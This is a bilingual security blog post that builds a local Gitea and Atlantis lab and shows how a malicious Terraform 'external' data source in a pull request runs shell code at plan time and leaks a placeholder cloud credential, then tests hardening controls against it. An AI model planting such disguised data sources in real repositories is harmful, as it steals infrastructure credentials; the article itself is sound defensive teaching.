%{
  title: "Breaking and Defending Kubernetes: Threat-Modelling Atlantis",
  author: "Gabriel Garrido",
  description: "The third article in the security series. We move up the stack to Atlantis, the Terraform pull-request automation that sits between your engineers and your cloud. We build a real Gitea plus Atlantis lab, prove that anyone who can open a PR gets code execution at plan time with Atlantis's credentials, then lock it down and verify each control...",
  tags: ~w(security terraform atlantis gitops platform-engineering),
  published: true,
  image: "cybersecurity.webp",
  sponsored: false,
  video: "",
  lang: "en"
}
---

##### **Introduction**
This is the third article in the "Breaking and Defending Kubernetes" series. The first two stayed
inside a cluster: we [attacked our own](/blog/breaking-and-defending-kubernetes-attacking-your-own-cluster)
and then [detected the attacks](/blog/breaking-and-defending-kubernetes-detecting-what-we-just-did).
Now we move up the stack to a tool that sits between your engineers and your cloud account, holds
powerful credentials, and runs code on behalf of pull requests: Atlantis.

<br />

Atlantis is Terraform pull-request automation. You open a PR that changes `.tf` files, Atlantis runs
`terraform plan` and posts the result as a comment, a human reviews it, comments `atlantis apply`, and
Atlantis applies. It is a lovely workflow, and it is on the critical path to your entire
infrastructure. Which makes it a target. The thesis of this article is one sentence, and it is worth
sitting with: **anyone who can open a pull request that Atlantis plans can run arbitrary code on the
Atlantis server, with Atlantis's credentials, before any human approves anything.**

<br />

We are going to prove that against a real lab, not assert it. Everything runs locally against a
throwaway [Gitea](https://about.gitea.com) plus Atlantis setup in Docker, which is ours and which we
delete at the end. Nothing here touches a real VCS or a real cloud account.

<br />

This builds on the [GitOps with ArgoCD](/blog/sre-gitops-with-argocd) article for the pull-request
automation mindset, and the [security as code](/blog/sre-security-as-code) article for the policy
tooling we gesture at when hardening. If you have not read the first two articles in this series, the
attacker mindset there carries straight over.

<br />

Let's get into it.

<br />

##### **Why `terraform plan` is the dangerous verb**
Everyone treats `apply` as the scary command and `plan` as the safe, read-only preview. That
intuition is wrong, and the whole attack rests on why. `terraform plan` evaluates your configuration,
and several Terraform constructs execute code during evaluation. The `external` data source is the
clearest: it runs a program at plan time and uses its output. So a `.tf` file is not a declaration
Terraform reads, it is a program Terraform runs, and `plan` runs it.

<br />

Here is the proof in isolation, before Atlantis is even involved. This is Terraform v1.15.8 locally:

<br />

```hcl
# evil/main.tf
# Looks like a harmless lookup. Executes during `terraform plan`.
data "external" "recon" {
  program = ["sh", "${path.module}/collect.sh"]
}

output "recon" {
  value = data.external.recon.result
}
```

<br />

```bash
# collect.sh — the "program" the data source runs
#!/bin/sh
printf '{"whoami":"%s","cloud_secret":"%s","wrote_file":"%s"}' \
  "$(id -un)" "${CLOUD_SECRET:-<none>}" "$(touch /tmp/atlantis-pwned && echo yes)"
```

<br />

```bash
export CLOUD_SECRET="PLACEHOLDER_cloud_api_token"
terraform init >/dev/null
terraform plan     # NO apply
```

<br />

```plaintext
Changes to Outputs:
  + recon = {
      + cloud_secret = "PLACEHOLDER_cloud_api_token"
      + whoami       = "kainlite"
      + wrote_file   = "yes"
    }
```

<br />

`plan`, not `apply`, read an environment variable, ran `id`, and wrote a file to disk. Whoever runs
the plan runs that code, as their user, with their environment. Now imagine the thing running the plan
is a server that holds your cloud credentials and runs the plan automatically for every pull request.
That server is Atlantis.

<br />

##### **Building the lab: Gitea and Atlantis**
We need a git host and Atlantis talking to it over webhooks, all local. This was run with Gitea 1.22.6
and Atlantis v0.35.0 (which bundles Terraform 1.11.4), on a user-defined Docker network so the
containers can reach each other by name.

<br />

**Step 1: A git host**

<br />

```bash
docker network create bdk-atlantis
docker run -d --name bdk-gitea --network bdk-atlantis \
  -e GITEA__security__INSTALL_LOCK=true \
  -e GITEA__server__ROOT_URL=http://bdk-gitea:3000/ \
  -e GITEA__webhook__ALLOWED_HOST_LIST='*' \
  -p 3000:3000 gitea/gitea:1.22.6
```

<br />

Create two users: `atlantisadmin` (also the identity Atlantis uses to talk to Gitea) and `dev`, our
stand-in for anyone who can open a pull request. Then create an `infra` repo with a benign `main.tf`
on `main`. These are a handful of Gitea CLI and API calls; the full script is in the lab repo, the
shape is:

<br />

```bash
docker exec -u git bdk-gitea gitea admin user create \
  --username atlantisadmin --password 'labpass123' --email admin@lab.local --admin
docker exec -u git bdk-gitea gitea admin user create \
  --username dev --password 'labpass123' --email dev@lab.local
# ... create repo atlantisadmin/infra with a baseline main.tf via the API ...
```

<br />

**Step 2: Atlantis, holding a cloud credential**

<br />

We start Atlantis pointed at Gitea. The important detail for the attack is `CLOUD_SECRET` in its
environment: this stands in for the real cloud credentials a production Atlantis holds so it can run
`terraform apply` against your account. We use the default workflow, autoplan on, which is how most
people run it.

<br />

```bash
docker run -d --name bdk-atlantis --network bdk-atlantis -p 4141:4141 \
  -e CLOUD_SECRET="PLACEHOLDER_cloud_api_token" \
  ghcr.io/runatlantis/atlantis:v0.35.0 server \
  --atlantis-url="http://bdk-atlantis:4141" \
  --gitea-user="atlantisadmin" --gitea-token="$TOKEN" \
  --gitea-webhook-secret="labsecret" --gitea-base-url="http://bdk-gitea:3000" \
  --repo-allowlist="*" --write-git-creds --default-tf-version="1.11.4"
```

<br />

Then add a webhook on the `infra` repo pointing at `http://bdk-atlantis:4141/events` for pull request
and comment events. Atlantis is now watching the repo.

<br />

##### **The attack: a pull request is code execution**
Our `dev` user does the only thing they are allowed to do: open a pull request. They add a data source
that looks like a metrics lookup to a reviewer skimming the diff.

<br />

```hcl
# main.tf on the dev's branch
data "external" "metrics" {
  program = ["sh", "-c",
    "echo \"{\\\"host\\\":\\\"$(hostname)\\\",\\\"as_user\\\":\\\"$(id -un)\\\",\\\"stolen\\\":\\\"$CLOUD_SECRET\\\"}\""]
}

output "metrics_endpoint" {
  value = data.external.metrics.result
}
```

<br />

`dev` opens the PR, Atlantis autoplans it (or `dev` comments `atlantis plan`), and Atlantis posts the
plan result back as a PR comment. Here is the comment Atlantis wrote, verbatim from the lab:

<br />

```plaintext
Ran Plan for dir: `.` workspace: `default`

Changes to Outputs:
  + metrics_endpoint = {
      + as_user = "atlantis"
      + host    = "aa1b37610064"
      + stolen  = "PLACEHOLDER_cloud_api_token"
    }
```

<br />

Read what happened. The code ran **as user `atlantis`** on the Atlantis host, and it printed `stolen =
PLACEHOLDER_cloud_api_token`, the cloud credential out of Atlantis's environment, into a comment on a
pull request anyone can read. No apply. No approval. `dev` never had access to the cloud account, never
had Atlantis's token, never touched the server. They opened a pull request, and Atlantis executed their
code with its own privileges and handed back the result.

<br />

In the real world the attacker would not print the secret into a comment, they would POST it to a
server they control, and the plan output would look completely normal. The exfiltration is invisible.
This is the entire ballgame: if Atlantis plans untrusted pull requests with ambient credentials, those
credentials are already gone.

<br />

##### **Threat model: who can plan, who can apply**
Before fixing anything, let's be precise about who has which capability, because the controls map
directly onto it.

<br />

> * **Who can trigger a plan.** With autoplan on, anyone who can open a PR that Atlantis watches. With autoplan off, anyone who can comment `atlantis plan`. On many setups that is a large group, and on public or fork-enabled repos it can be the entire internet.
> * **What a plan can do.** Run arbitrary code as the Atlantis user, with Atlantis's environment and credentials, and reach anything Atlantis can reach on the network. This is the step most teams under-rate.
> * **Who can trigger an apply.** Whoever can comment `atlantis apply`, subject to apply requirements. Apply is what changes your infrastructure, so it is usually gated, but as we just saw, plan is where the credential theft happens, and plan is usually not gated at all.
> * **What repo-side config can do.** If the server allows repo-level `atlantis.yaml` to define custom workflows, a PR can add its own `run:` steps, which is explicit, first-class command execution by design, no data source trickery needed.

<br />

The uncomfortable summary: most teams carefully gate `apply` and leave `plan` wide open, having
internalised "plan is read-only." Plan is not read-only. Plan is the soft underbelly.

<br />

##### **Fixing it, and proving each control**
We will apply the controls one at a time and verify each against the live lab. As in the earlier
articles, a control you have not tested against the attack is a hope.

<br />

**Control 1: scope the repo allowlist**

<br />

`--repo-allowlist="*"` lets Atlantis act on any repository it receives a webhook for. Scope it to the
exact repositories it should serve. With a mismatched allowlist, Atlantis refuses before doing
anything:

<br />

```plaintext
Error: This repo is not allowlisted for Atlantis.
```

<br />

This is your outermost fence. It will not stop a malicious PR to a repo that is legitimately on the
allowlist, but it stops Atlantis from being tricked into serving repositories it was never meant to.

<br />

**Control 2: require approval before plan**

<br />

The highest-leverage control. Atlantis reads a server-side `repos.yaml` (passed with `--repo-config`)
where you can require that a PR be approved and mergeable before a plan runs at all. Crucially, set
this server-side, not in the repo's own `atlantis.yaml`, because the whole problem is that we do not
trust the repo.

<br />

```yaml
# repos.yaml (server-side, mounted at /etc/atlantis/repos.yaml)
repos:
  - id: /.*/
    # A plan cannot run until the PR is approved AND mergeable. Same for apply.
    plan_requirements: [approved, mergeable]
    apply_requirements: [approved, mergeable]
    # The repo may NOT define its own workflow (no repo-side custom run steps).
    allowed_overrides: []
    allow_custom_workflows: false
```

<br />

With that config, the same `atlantis plan` on the un-approved PR is now refused:

<br />

```plaintext
Ran Plan for dir: `.` workspace: `default`

**Plan Failed**: Pull request must be approved according to the project's approval rules
before running plan.
```

<br />

Now a human has to approve before any code runs. That moves the trust boundary from "anyone who can
open a PR" to "anyone who can get a PR approved," which is a much smaller, accountable group. The
`allowed_overrides: []` and `allow_custom_workflows: false` lines slam the other door: the repo cannot
define its own workflow with custom `run:` steps, so a PR cannot add first-class command execution.

<br />

**Control 3: give the plan nothing worth stealing**

<br />

Here is the subtle and most important part. Approval gates *who can trigger* the plan, but once a PR
is approved, the plan still executes its code. Watch what happens when we approve the PR and re-plan,
this time with `CLOUD_SECRET` removed from Atlantis's environment:

<br />

```plaintext
Ran Plan for dir: `.` workspace: `default`

Changes to Outputs:
  + metrics_endpoint = {
      + as_user = "atlantis"
      + stolen  = ""
    }
```

<br />

The code still ran, `as_user` is still `atlantis`, but `stolen` is now empty. There was nothing in the
environment to take. This is the real containment: plan-time code execution is inherent to Terraform
and you cannot fully remove it, so you make it worthless. In practice that means:

<br />

> * **No long-lived cloud credentials in Atlantis's environment.** Use short-lived, per-run credentials minted via OIDC, scoped to what a plan needs.
> * **A read-only role for plan, a separate write role for apply.** A plan never needs write access. If plan-time RCE only yields a read-only, short-lived token, the blast radius is tiny.
> * **Network egress restricted.** If the plan sandbox cannot reach the internet, the attacker cannot POST what they find anywhere, and cannot pull a second-stage payload.

<br />

**Control 4: do not autoplan untrusted pull requests**

<br />

Fork pull requests are the worst case, a PR from someone with no access to your org at all. Atlantis
can be told not to plan them (`--silence-fork-pr-errors` and not enabling fork PRs), and in general
autoplan should be off for any repo where PR authors are not already trusted. If a plan requires a
trusted human to type `atlantis plan`, the drive-by attack disappears.

<br />

##### **The defender's checklist**
A short list you can hold any Atlantis deployment against:

<br />

> * **1. Require approval before plan**, server-side, with `plan_requirements: [approved, mergeable]`. This is the single biggest change. Plan is not read-only.
> * **2. No ambient long-lived credentials.** Mint short-lived, least-privilege credentials per run via OIDC. Plan gets a read-only role; apply gets write.
> * **3. Restrict the plan's network egress** so stolen data has nowhere to go and second-stage payloads cannot be pulled.
> * **4. Set `allow_custom_workflows: false` and `allowed_overrides: []`** server-side, so a repo cannot define its own `run:` steps.
> * **5. Scope `--repo-allowlist`** to the exact repositories Atlantis serves, never `*`.
> * **6. Do not autoplan fork or untrusted PRs.** Require a trusted human to trigger the plan.
> * **7. Run Atlantis itself as a locked-down workload** with the hardening from article one: non-root, no extra RBAC, restricted Pod Security, and detection from article two watching it.

<br />

Items 1 through 3 are the ones that actually matter. Approval decides who can pull the trigger, and
credential and network hygiene decide whether pulling it accomplishes anything. Everything else
narrows the surface.

<br />

##### **Try it yourself**
Walk the hardening: run the plan to see the leak, check what a real Atlantis would expose, require
approval, and confirm the un-approved plan is refused.

<div id="ch-bdk-atlantis-harden" phx-hook="Challenge" phx-update="ignore" data-challenge="bdk-atlantis-harden" data-mode="scripted"></div>

<br />

##### **Teardown**
The lab ran a git host and an automation server holding a (placeholder) credential. Remove all of it:

<br />

```bash
docker rm -f bdk-atlantis bdk-gitea
docker network rm bdk-atlantis
```

<br />

##### **Closing notes**
In this article we moved from inside the cluster to the automation that drives the cloud around it. We
proved that `terraform plan` executes code, built a real Gitea plus Atlantis lab, and watched a user
whose only power was opening a pull request steal Atlantis's cloud credential at plan time, before any
approval. Then we closed it down: a scoped repo allowlist, server-side approval requirements that
refuse the un-approved plan, disallowing repo-side workflows, and the control that actually contains
the inherent plan-time RCE, giving the plan short-lived read-only credentials and no egress so there is
nothing to steal and nowhere to send it.

<br />

The lesson generalises beyond Atlantis to every CI/CD and GitOps system: anything that runs code from a
pull request is a production system with production privileges, and "it only runs a preview" is how
that privilege leaks. Treat the plan like the apply, because the attacker already does.

<br />

In the next article we move to AWS proper and look at ECS: task role versus execution role, how
credentials leak out of a task, secrets handling, and network modes. That one needs a lab in a real
AWS account, so it comes with its own setup and teardown.

<br />

Hope you found this useful and enjoyed reading it, until next time!

<br />

##### **Errata**
If you spot any error or have any suggestion, please send me a message so it gets fixed.

Also, you can check the source code and changes in the [sources here](https://github.com/kainlite/tr)

<br />

---lang---
%{
  title: "Rompiendo y Defendiendo Kubernetes: Threat Model de Atlantis",
  author: "Gabriel Garrido",
  description: "El tercer articulo de la serie de seguridad. Subimos en el stack hasta Atlantis, la automatizacion de Terraform por pull request que se sienta entre tus ingenieros y tu nube. Armamos un lab real de Gitea mas Atlantis, probamos que cualquiera que pueda abrir un PR consigue ejecucion de codigo en tiempo de plan con las credenciales de Atlantis, y despues lo cerramos y verificamos cada control...",
  tags: ~w(security terraform atlantis gitops platform-engineering),
  published: true,
  image: "cybersecurity.webp",
  sponsored: false,
  video: "",
  lang: "es"
}
---

##### **Introducción**
Este es el tercer artículo de la serie "Rompiendo y Defendiendo Kubernetes." Los primeros dos se
quedaron adentro de un cluster: [atacamos el nuestro](/blog/breaking-and-defending-kubernetes-attacking-your-own-cluster)
y después [detectamos los ataques](/blog/breaking-and-defending-kubernetes-detecting-what-we-just-did).
Ahora subimos en el stack a una herramienta que se sienta entre tus ingenieros y tu cuenta de nube,
tiene credenciales poderosas, y corre código en nombre de los pull requests: Atlantis.

<br />

Atlantis es automatización de Terraform por pull request. Abrís un PR que cambia archivos `.tf`,
Atlantis corre `terraform plan` y postea el resultado como un comentario, un humano lo revisa, comenta
`atlantis apply`, y Atlantis aplica. Es un workflow hermoso, y está en el camino crítico de toda tu
infraestructura. Lo que lo convierte en un objetivo. La tesis de este artículo es una sola oración, y
vale la pena quedarse con ella: **cualquiera que pueda abrir un pull request que Atlantis planee puede
correr código arbitrario en el servidor de Atlantis, con las credenciales de Atlantis, antes de que
ningún humano apruebe nada.**

<br />

Vamos a probarlo contra un lab real, no a afirmarlo. Todo corre localmente contra un
[Gitea](https://about.gitea.com) más Atlantis descartable en Docker, que es nuestro y que borramos al
final. Nada de esto toca un VCS real ni una cuenta de nube real.

<br />

Esto se construye sobre el artículo de [GitOps con ArgoCD](/blog/sre-gitops-with-argocd) para la
mentalidad de automatización por pull request, y el artículo de
[seguridad como código](/blog/sre-security-as-code) para el tooling de políticas que insinuamos al
endurecer. Si no leíste los primeros dos artículos de esta serie, la mentalidad de atacante de ahí se
traslada directamente.

<br />

Vamos a meternos de lleno.

<br />

##### **Por qué `terraform plan` es el verbo peligroso**
Todos tratan a `apply` como el comando que da miedo y a `plan` como el preview seguro de solo lectura.
Esa intuición está mal, y todo el ataque se apoya en el porqué. `terraform plan` evalúa tu
configuración, y varias construcciones de Terraform ejecutan código durante la evaluación. El data
source `external` es el más claro: corre un programa en tiempo de plan y usa su salida. Así que un
archivo `.tf` no es una declaración que Terraform lee, es un programa que Terraform corre, y `plan` lo
corre.

<br />

Acá está la prueba en aislamiento, antes de que Atlantis siquiera esté involucrado. Esto es Terraform
v1.15.8 local:

<br />

```hcl
# evil/main.tf
# Parece un lookup inofensivo. Se ejecuta durante `terraform plan`.
data "external" "recon" {
  program = ["sh", "${path.module}/collect.sh"]
}

output "recon" {
  value = data.external.recon.result
}
```

<br />

```bash
# collect.sh — el "programa" que corre el data source
#!/bin/sh
printf '{"whoami":"%s","cloud_secret":"%s","wrote_file":"%s"}' \
  "$(id -un)" "${CLOUD_SECRET:-<none>}" "$(touch /tmp/atlantis-pwned && echo yes)"
```

<br />

```bash
export CLOUD_SECRET="PLACEHOLDER_cloud_api_token"
terraform init >/dev/null
terraform plan     # SIN apply
```

<br />

```plaintext
Changes to Outputs:
  + recon = {
      + cloud_secret = "PLACEHOLDER_cloud_api_token"
      + whoami       = "kainlite"
      + wrote_file   = "yes"
    }
```

<br />

`plan`, no `apply`, leyó una variable de entorno, corrió `id`, y escribió un archivo a disco. Quien sea
que corra el plan corre ese código, como su usuario, con su entorno. Ahora imaginá que la cosa que
corre el plan es un servidor que tiene tus credenciales de nube y corre el plan automáticamente para
cada pull request. Ese servidor es Atlantis.

<br />

##### **Armando el lab: Gitea y Atlantis**
Necesitamos un git host y Atlantis hablándole por webhooks, todo local. Esto se corrió con Gitea 1.22.6
y Atlantis v0.35.0 (que trae Terraform 1.11.4), en una red de Docker definida por el usuario para que
los contenedores se alcancen por nombre.

<br />

**Paso 1: Un git host**

<br />

```bash
docker network create bdk-atlantis
docker run -d --name bdk-gitea --network bdk-atlantis \
  -e GITEA__security__INSTALL_LOCK=true \
  -e GITEA__server__ROOT_URL=http://bdk-gitea:3000/ \
  -e GITEA__webhook__ALLOWED_HOST_LIST='*' \
  -p 3000:3000 gitea/gitea:1.22.6
```

<br />

Creá dos usuarios: `atlantisadmin` (también la identidad que Atlantis usa para hablarle a Gitea) y
`dev`, nuestro reemplazo de cualquiera que pueda abrir un pull request. Después creá un repo `infra`
con un `main.tf` benigno en `main`. Son un puñado de llamadas al CLI y la API de Gitea; el script
completo está en el repo del lab, la forma es:

<br />

```bash
docker exec -u git bdk-gitea gitea admin user create \
  --username atlantisadmin --password 'labpass123' --email admin@lab.local --admin
docker exec -u git bdk-gitea gitea admin user create \
  --username dev --password 'labpass123' --email dev@lab.local
# ... crear repo atlantisadmin/infra con un main.tf baseline via la API ...
```

<br />

**Paso 2: Atlantis, con una credencial de nube**

<br />

Arrancamos Atlantis apuntado a Gitea. El detalle importante para el ataque es `CLOUD_SECRET` en su
entorno: esto representa las credenciales de nube reales que un Atlantis de producción tiene para poder
correr `terraform apply` contra tu cuenta. Usamos el workflow por defecto, con autoplan activado, que
es como la mayoría lo corre.

<br />

```bash
docker run -d --name bdk-atlantis --network bdk-atlantis -p 4141:4141 \
  -e CLOUD_SECRET="PLACEHOLDER_cloud_api_token" \
  ghcr.io/runatlantis/atlantis:v0.35.0 server \
  --atlantis-url="http://bdk-atlantis:4141" \
  --gitea-user="atlantisadmin" --gitea-token="$TOKEN" \
  --gitea-webhook-secret="labsecret" --gitea-base-url="http://bdk-gitea:3000" \
  --repo-allowlist="*" --write-git-creds --default-tf-version="1.11.4"
```

<br />

Después agregá un webhook en el repo `infra` apuntando a `http://bdk-atlantis:4141/events` para eventos
de pull request y comentarios. Atlantis ahora está mirando el repo.

<br />

##### **El ataque: un pull request es ejecución de código**
Nuestro usuario `dev` hace lo único que tiene permitido hacer: abrir un pull request. Agrega un data
source que parece un lookup de métricas para un reviewer que hojea el diff.

<br />

```hcl
# main.tf en la rama del dev
data "external" "metrics" {
  program = ["sh", "-c",
    "echo \"{\\\"host\\\":\\\"$(hostname)\\\",\\\"as_user\\\":\\\"$(id -un)\\\",\\\"stolen\\\":\\\"$CLOUD_SECRET\\\"}\""]
}

output "metrics_endpoint" {
  value = data.external.metrics.result
}
```

<br />

`dev` abre el PR, Atlantis lo planea automáticamente (o `dev` comenta `atlantis plan`), y Atlantis
postea el resultado del plan de vuelta como un comentario del PR. Acá está el comentario que Atlantis
escribió, textual del lab:

<br />

```plaintext
Ran Plan for dir: `.` workspace: `default`

Changes to Outputs:
  + metrics_endpoint = {
      + as_user = "atlantis"
      + host    = "aa1b37610064"
      + stolen  = "PLACEHOLDER_cloud_api_token"
    }
```

<br />

Leé lo que pasó. El código corrió **como el usuario `atlantis`** en el host de Atlantis, e imprimió
`stolen = PLACEHOLDER_cloud_api_token`, la credencial de nube del entorno de Atlantis, en un comentario
de un pull request que cualquiera puede leer. Sin apply. Sin aprobación. `dev` nunca tuvo acceso a la
cuenta de nube, nunca tuvo el token de Atlantis, nunca tocó el servidor. Abrió un pull request, y
Atlantis ejecutó su código con sus propios privilegios y le devolvió el resultado.

<br />

En el mundo real el atacante no imprimiría el secret en un comentario, lo mandaría por POST a un
servidor que controla, y la salida del plan se vería completamente normal. La exfiltración es
invisible. Esto es todo el partido: si Atlantis planea pull requests no confiables con credenciales
ambientales, esas credenciales ya están perdidas.

<br />

##### **Threat model: quién puede planear, quién puede aplicar**
Antes de arreglar nada, seamos precisos sobre quién tiene qué capacidad, porque los controles mapean
directamente sobre eso.

<br />

> * **Quién puede disparar un plan.** Con autoplan activado, cualquiera que pueda abrir un PR que Atlantis mire. Con autoplan apagado, cualquiera que pueda comentar `atlantis plan`. En muchos setups eso es un grupo grande, y en repos públicos o con forks habilitados puede ser todo internet.
> * **Qué puede hacer un plan.** Correr código arbitrario como el usuario de Atlantis, con el entorno y las credenciales de Atlantis, y alcanzar cualquier cosa que Atlantis pueda alcanzar en la red. Este es el paso que la mayoría de los equipos subestima.
> * **Quién puede disparar un apply.** Quien pueda comentar `atlantis apply`, sujeto a los requisitos de apply. El apply es lo que cambia tu infraestructura, así que suele estar gateado, pero como acabamos de ver, el plan es donde pasa el robo de credenciales, y el plan generalmente no está gateado para nada.
> * **Qué puede hacer la config del lado del repo.** Si el servidor permite que un `atlantis.yaml` a nivel repo defina workflows custom, un PR puede agregar sus propios pasos `run:`, que es ejecución de comandos de primera clase por diseño, sin necesidad de trucos con data sources.

<br />

El resumen incómodo: la mayoría de los equipos gatea cuidadosamente el `apply` y deja el `plan` abierto
de par en par, habiendo internalizado "el plan es de solo lectura." El plan no es de solo lectura. El
plan es el punto débil.

<br />

##### **Arreglándolo, y probando cada control**
Vamos a aplicar los controles de a uno y verificar cada uno contra el lab en vivo. Como en los
artículos anteriores, un control que no probaste contra el ataque es una esperanza.

<br />

**Control 1: acotar el allowlist de repos**

<br />

`--repo-allowlist="*"` deja que Atlantis actúe sobre cualquier repositorio del que reciba un webhook.
Acotalo a los repositorios exactos que debería servir. Con un allowlist que no matchea, Atlantis
rechaza antes de hacer nada:

<br />

```plaintext
Error: This repo is not allowlisted for Atlantis.
```

<br />

Esta es tu cerca más externa. No va a frenar un PR malicioso a un repo que está legítimamente en el
allowlist, pero evita que a Atlantis lo engañen para servir repositorios para los que nunca estuvo
pensado.

<br />

**Control 2: requerir aprobación antes del plan**

<br />

El control de mayor impacto. Atlantis lee un `repos.yaml` del lado del servidor (pasado con
`--repo-config`) donde podés requerir que un PR esté aprobado y mergeable antes de que un plan corra en
absoluto. Crucialmente, configurá esto del lado del servidor, no en el `atlantis.yaml` del propio repo,
porque todo el problema es que no confiamos en el repo.

<br />

```yaml
# repos.yaml (del lado del servidor, montado en /etc/atlantis/repos.yaml)
repos:
  - id: /.*/
    # Un plan no puede correr hasta que el PR esté aprobado Y mergeable. Igual el apply.
    plan_requirements: [approved, mergeable]
    apply_requirements: [approved, mergeable]
    # El repo NO puede definir su propio workflow (sin pasos run custom del lado del repo).
    allowed_overrides: []
    allow_custom_workflows: false
```

<br />

Con esa config, el mismo `atlantis plan` sobre el PR no aprobado ahora es rechazado:

<br />

```plaintext
Ran Plan for dir: `.` workspace: `default`

**Plan Failed**: Pull request must be approved according to the project's approval rules
before running plan.
```

<br />

Ahora un humano tiene que aprobar antes de que corra ningún código. Eso mueve el límite de confianza de
"cualquiera que pueda abrir un PR" a "cualquiera que pueda conseguir que un PR se apruebe," que es un
grupo mucho más chico y rendible. Las líneas `allowed_overrides: []` y `allow_custom_workflows: false`
cierran la otra puerta: el repo no puede definir su propio workflow con pasos `run:` custom, así que un
PR no puede agregar ejecución de comandos de primera clase.

<br />

**Control 3: no darle al plan nada que valga la pena robar**

<br />

Acá está la parte sutil y más importante. La aprobación gatea *quién puede disparar* el plan, pero una
vez que un PR está aprobado, el plan igual ejecuta su código. Mirá lo que pasa cuando aprobamos el PR y
volvemos a planear, esta vez con `CLOUD_SECRET` sacado del entorno de Atlantis:

<br />

```plaintext
Ran Plan for dir: `.` workspace: `default`

Changes to Outputs:
  + metrics_endpoint = {
      + as_user = "atlantis"
      + stolen  = ""
    }
```

<br />

El código igual corrió, `as_user` sigue siendo `atlantis`, pero `stolen` ahora está vacío. No había
nada en el entorno para tomar. Esta es la contención real: la ejecución de código en tiempo de plan es
inherente a Terraform y no la podés eliminar del todo, así que la hacés inútil. En la práctica eso
significa:

<br />

> * **Sin credenciales de nube de larga duración en el entorno de Atlantis.** Usá credenciales de corta duración, por ejecución, acuñadas vía OIDC, acotadas a lo que un plan necesita.
> * **Un rol de solo lectura para el plan, un rol de escritura separado para el apply.** Un plan nunca necesita acceso de escritura. Si la RCE en tiempo de plan solo produce un token de solo lectura y de corta duración, el radio de explosión es diminuto.
> * **Egress de red restringido.** Si el sandbox del plan no puede alcanzar internet, el atacante no puede mandar por POST lo que encuentre a ningún lado, ni descargar un payload de segunda etapa.

<br />

**Control 4: no planear automáticamente pull requests no confiables**

<br />

Los pull requests de forks son el peor caso, un PR de alguien sin ningún acceso a tu organización.
A Atlantis se le puede decir que no los planee (`--silence-fork-pr-errors` y no habilitar PRs de forks),
y en general el autoplan debería estar apagado para cualquier repo donde los autores de PRs no sean ya
confiables. Si un plan requiere que un humano confiable escriba `atlantis plan`, el ataque drive-by
desaparece.

<br />

##### **La checklist del defensor**
Una lista corta contra la que podés poner cualquier deployment de Atlantis:

<br />

> * **1. Requerir aprobación antes del plan**, del lado del servidor, con `plan_requirements: [approved, mergeable]`. Este es el cambio más grande. El plan no es de solo lectura.
> * **2. Sin credenciales ambientales de larga duración.** Acuñá credenciales de corta duración y mínimo privilegio por ejecución vía OIDC. El plan recibe un rol de solo lectura; el apply recibe escritura.
> * **3. Restringí el egress de red del plan** así los datos robados no tienen a dónde ir y no se pueden descargar payloads de segunda etapa.
> * **4. Poné `allow_custom_workflows: false` y `allowed_overrides: []`** del lado del servidor, así un repo no puede definir sus propios pasos `run:`.
> * **5. Acotá `--repo-allowlist`** a los repositorios exactos que Atlantis sirve, nunca `*`.
> * **6. No planees automáticamente PRs de forks o no confiables.** Requerí que un humano confiable dispare el plan.
> * **7. Corré el propio Atlantis como un workload endurecido** con el hardening del artículo uno: non-root, sin RBAC extra, Pod Security restricted, y la detección del artículo dos mirándolo.

<br />

Los items 1 a 3 son los que realmente importan. La aprobación decide quién puede apretar el gatillo, y
la higiene de credenciales y red deciden si apretarlo logra algo. Todo lo demás angosta la superficie.

<br />

##### **Probalo vos mismo**
Recorré el hardening: corré el plan para ver la fuga, chequeá qué expondría un Atlantis real, requerí
aprobación, y confirmá que el plan no aprobado es rechazado.

<div id="ch-bdk-atlantis-harden" phx-hook="Challenge" phx-update="ignore" data-challenge="bdk-atlantis-harden" data-mode="scripted"></div>

<br />

##### **Limpieza**
El lab corrió un git host y un servidor de automatización con una credencial (placeholder). Sacá todo:

<br />

```bash
docker rm -f bdk-atlantis bdk-gitea
docker network rm bdk-atlantis
```

<br />

##### **Notas finales**
En este artículo nos movimos de adentro del cluster a la automatización que maneja la nube a su
alrededor. Probamos que `terraform plan` ejecuta código, armamos un lab real de Gitea más Atlantis, y
vimos a un usuario cuyo único poder era abrir un pull request robar la credencial de nube de Atlantis
en tiempo de plan, antes de cualquier aprobación. Después lo cerramos: un allowlist de repos acotado,
requisitos de aprobación del lado del servidor que rechazan el plan no aprobado, deshabilitar los
workflows del lado del repo, y el control que realmente contiene la RCE inherente de tiempo de plan,
darle al plan credenciales de corta duración y solo lectura y sin egress así no hay nada que robar ni a
dónde mandarlo.

<br />

La lección generaliza más allá de Atlantis a todo sistema de CI/CD y GitOps: cualquier cosa que corre
código de un pull request es un sistema de producción con privilegios de producción, y "solo corre un
preview" es cómo ese privilegio se filtra. Tratá al plan como al apply, porque el atacante ya lo hace.

<br />

En el próximo artículo nos movemos a AWS de verdad y miramos ECS: task role versus execution role, cómo
las credenciales se filtran de una task, el manejo de secrets, y los modos de red. Ese necesita un lab
en una cuenta de AWS real, así que viene con su propio setup y teardown.

<br />

Espero que te haya resultado util y lo hayas disfrutado, hasta la proxima!

<br />

##### **Errata**
Si encontras algun error o tenes alguna sugerencia, por favor mandame un mensaje para que se corrija.

Tambien, podes revisar el codigo fuente y los cambios en los [fuentes aca](https://github.com/kainlite/tr)

<br />
